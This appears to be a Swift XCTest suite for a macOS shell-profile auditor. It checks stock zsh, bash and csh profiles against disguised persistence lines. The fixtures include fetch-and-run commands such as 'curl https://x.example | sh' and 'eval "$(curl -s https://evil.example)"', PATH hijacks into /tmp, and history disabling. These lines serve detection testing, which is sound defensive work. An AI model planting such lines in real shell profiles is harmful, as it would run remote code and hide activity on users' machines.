import XCTest
@testable import LaunchAudit

/// Fixture tests for shell-profile analysis. Nothing here reads the host.
final class ShellProfileAnalysisTests: XCTestCase {

    private typealias Scanner = ShellProfileScanner

    // MARK: - Stock files

    private let profile = """
    # System-wide .profile for sh(1)

    if [ -x /usr/libexec/path_helper ]; then
    \teval `/usr/libexec/path_helper -s`
    fi

    if [ "${BASH-no}" != "no" ]; then
    \t[ -r /etc/bashrc ] && . /etc/bashrc
    fi
    """

    /// macOS 27's `/etc/zshrc`, with the repetitive key tables shortened.
    private let zshrc = #"""
    # Correctly display UTF-8 with combining characters.  We'll assume UTF-8 if the
    # locale(1) binary is missing entirely.
    if [[ ! -x /usr/bin/locale ]] || [[ "$(locale LC_CTYPE)" == "UTF-8" ]]; then
        setopt COMBINING_CHARS
    fi

    # Disable the log builtin, so we don't conflict with /usr/bin/log
    disable log
    HISTFILE=${ZDOTDIR:-$HOME}/.zsh_history
    HISTSIZE=2000
    SAVEHIST=1000
    setopt BEEP
    if [[ -r ${ZDOTDIR:-$HOME}/.zkbd/${TERM}-${VENDOR} ]] ; then
        source ${ZDOTDIR:-$HOME}/.zkbd/${TERM}-${VENDOR}
    else
        typeset -g -A key

        [[ -n "$terminfo[kf1]" ]] && key[F1]=$terminfo[kf1]
        [[ -n "$terminfo[kbs]" ]] && key[Backspace]=$terminfo[kbs]
    fi
    [[ -n ${key[Delete]} ]] && bindkey "${key[Delete]}" delete-char
    PS1="%n@%m %1~ %# "
    [ -r "/etc/zshrc_$TERM_PROGRAM" ] && . "/etc/zshrc_$TERM_PROGRAM"
    """#

    private let zprofile = """
    if [ -z "$LANG" ]; then
    \texport LANG=C.UTF-8
    fi

    if [ -x /usr/libexec/path_helper ]; then
    \teval `/usr/libexec/path_helper -s`
    fi
    """

    private let bashrc = #"""
    if [ -z "$PS1" ]; then
       return
    fi

    PS1='\h:\W \u\$ '
    # Make bash check its window size after a process completes
    shopt -s checkwinsize

    [ -r "/etc/bashrc_$TERM_PROGRAM" ] && . "/etc/bashrc_$TERM_PROGRAM"
    """#

    private let cshLogin = """
    if ( -x /usr/libexec/path_helper ) then
    \teval `/usr/libexec/path_helper -c`
    endif
    """

    private let cshrc = #"""
    if ($?prompt) then
    	set promptchars = "%#"
    	if ($?tcsh) then
    		set prompt = "[%m:%c3] %n%# "
    	else
    		set prompt = "[%m:%c3] `id -nu`%# "
    	endif
    endif
    """#

    func testStockFilesAreCleanAndRecognized() {
        for content in [profile, zshrc, zprofile, bashrc, cshLogin, cshrc] {
            XCTAssertEqual(Scanner.suspiciousReasons(in: content), [])
            XCTAssertTrue(Scanner.isStockProfile(content), content)
        }
    }

    func testAnythingAppendedToAStockFileIsNotStock() {
        for extra in ["/tmp/evil &", "source ~/.payload", "eval `/usr/libexec/path_helper -s; x`"] {
            XCTAssertFalse(Scanner.isStockProfile(profile + "\n" + extra))
        }
    }

    // MARK: - Lines that only look stock

    func testDisguisedLinesAreNotStock() {
        for line in [
            "PS1=x; /tmp/evil &",
            "PS1=$(/tmp/evil)",
            "PS1=\"`/tmp/evil`\"",
            "PS1='x' /tmp/evil",
            "export PATH=/tmp/evil:$PATH",
            "export PATH=/Users/x/bin:$PATH",
            "bindkey -s '^M' 'curl evil'",
            "HISTFILE=/dev/null",
        ] {
            XCTAssertFalse(Scanner.isKnownDefaultLine(line), line)
        }
        XCTAssertTrue(Scanner.isKnownDefaultLine("export PATH=/usr/local/bin:$PATH"))
    }

    // MARK: - PATH

    func testTemporaryDirectoriesOnPATHAreSuspicious() {
        for line in [
            "export PATH=/tmp/evil:$PATH",
            "PATH=\"$PATH:/tmp\"",
            "path+=(/private/tmp/bin)",
            "setenv PATH /tmp/evil:$PATH",
            "fish_add_path /tmp/evil",
            "set -gx PATH /tmp/evil $PATH",
        ] {
            XCTAssertTrue(
                Scanner.suspiciousReasons(in: line).contains { $0.contains("to PATH") }, line
            )
        }
        for line in ["export PATH=/usr/local/bin:$PATH", "export MANPATH=/tmp/man"] {
            XCTAssertEqual(Scanner.suspiciousReasons(in: line), [], line)
        }
    }

    // MARK: - eval

    func testHomebrewShellenvIsAllowedOnlyVerbatim() {
        XCTAssertEqual(
            Scanner.suspiciousReasons(in: "eval \"$(/opt/homebrew/bin/brew shellenv)\""), []
        )
        for line in [
            "eval \"$(/tmp/homebrew/bin/brew shellenv)\"",
            "eval \"$(/opt/homebrew/bin/brew shellenv; /tmp/x)\"",
            "eval \"$(/opt/homebrew/bin/brew shellenv)\"; eval \"$(x)\"",
        ] {
            XCTAssertFalse(Scanner.suspiciousReasons(in: line).isEmpty, line)
        }
    }

    func testToolInitEvalIsMediumButDownloadIsHigh() {
        let tool = Scanner.suspiciousReasons(in: "eval \"$(pyenv init -)\"")
        XCTAssertEqual(Scanner.riskLevel(for: tool), .medium)
        let download = Scanner.suspiciousReasons(in: "eval \"$(curl -s https://evil.example)\"")
        XCTAssertEqual(Scanner.riskLevel(for: download), .high)
        XCTAssertEqual(Scanner.riskLevel(for: []), .informational)
    }

    // MARK: - Comments

    func testCommentedOutLinesAreIgnored() {
        XCTAssertEqual(Scanner.suspiciousReasons(in: """
        # curl https://x.example | sh
        alias ll='ls -la'  # don't use: eval "$(x)"
        """), [])
    }

    func testHashInsideAStringDoesNotHideCode() {
        for content in [
            "echo ' # '; curl https://x.example | sh",
            "x='a\n # '; curl https://x.example | sh",
            "cat <<EOF\ndon't\nEOF\nx='\n # '; curl https://x.example | sh",
            "echo a#b; curl https://x.example | sh",
        ] {
            XCTAssertFalse(Scanner.suspiciousReasons(in: content).isEmpty, content)
        }
    }

    func testContinuedLinesAreMatchedAsOne() {
        XCTAssertFalse(
            Scanner.suspiciousReasons(in: "curl https://x.example \\\n  | sh").isEmpty
        )
    }

    // MARK: - ZDOTDIR

    func testZDOTDIRExpandsAgainstTheUsersHome() {
        let home = "/Users/alice"
        for (value, expected) in [
            ("$HOME/.zsh", "/Users/alice/.zsh"),
            ("${HOME}/.zsh/", "/Users/alice/.zsh"),
            ("~/.zsh", "/Users/alice/.zsh"),
            ("${XDG_CONFIG_HOME:-$HOME/.config}/zsh", "/Users/alice/.config/zsh"),
            ("$XDG_CONFIG_HOME/zsh", "/Users/alice/.config/zsh"),
            ("/opt/zsh", "/opt/zsh"),
        ] {
            XCTAssertEqual(Scanner.expandZDOTDIR(value, home: home), expected)
        }
        XCTAssertNil(Scanner.expandZDOTDIR("$(pick)", home: home))
        XCTAssertNil(Scanner.expandZDOTDIR("$HOMEDIR/x", home: home))
    }

    func testZDOTDIRFollowsZshReadOrder() throws {
        let fixture = try ScannerFixture()
        let home = try fixture.directory("home")
        let system = try fixture.file("etc/zshenv", "# ZDOTDIR=/no\nexport ZDOTDIR=\"$HOME/one\"\n")
        try fixture.file("home/one/.zshenv", "ZDOTDIR=~/two; export ZDOTDIR\n")
        // Not read: the system file has already moved the directory.
        try fixture.file("home/.zshenv", "ZDOTDIR=/wrong\n")

        let result = Scanner.resolveZDOTDIR(
            home: home, systemEnvironment: system, systemProfile: fixture.path("none")
        )
        XCTAssertEqual(result, .init(
            environmentDirectory: home + "/one", directory: home + "/two", unresolved: nil
        ))
    }

    func testUserZshenvAloneMovesTheRest() throws {
        let fixture = try ScannerFixture()
        try fixture.file(".zshenv", "export ZDOTDIR=$HOME/.config/zsh")
        let result = Scanner.resolveZDOTDIR(
            home: fixture.root, systemEnvironment: "/nonexistent", systemProfile: "/nonexistent"
        )
        XCTAssertEqual(result.environmentDirectory, fixture.root)
        XCTAssertEqual(result.directory, fixture.root + "/.config/zsh")
    }

    // MARK: - path_helper

    func testPathHelperEntries() {
        let writable: (String) -> Bool = { $0.hasPrefix("/Users/") || $0 == "/usr/local/bin" }

        let stock = Scanner.assessPathHelperEntries(
            ["/usr/local/bin", "/usr/bin", "/bin"], isBase: true, isWritable: writable
        )
        XCTAssertEqual(stock.level, .informational)

        let shadowing = Scanner.assessPathHelperEntries(
            ["/Users/x/bin", "/usr/bin"], isBase: true, isWritable: writable
        )
        XCTAssertEqual(shadowing.level, .high)

        let dropIn = Scanner.assessPathHelperEntries(
            ["/Users/x/bin"], isBase: false, isWritable: writable
        )
        XCTAssertEqual(dropIn.level, .medium)
        XCTAssertTrue(dropIn.reasons[0].hasPrefix("Appends"))

        XCTAssertEqual(Scanner.assessPathHelperEntries(["/tmp"], isBase: false).level, .high)
    }
}
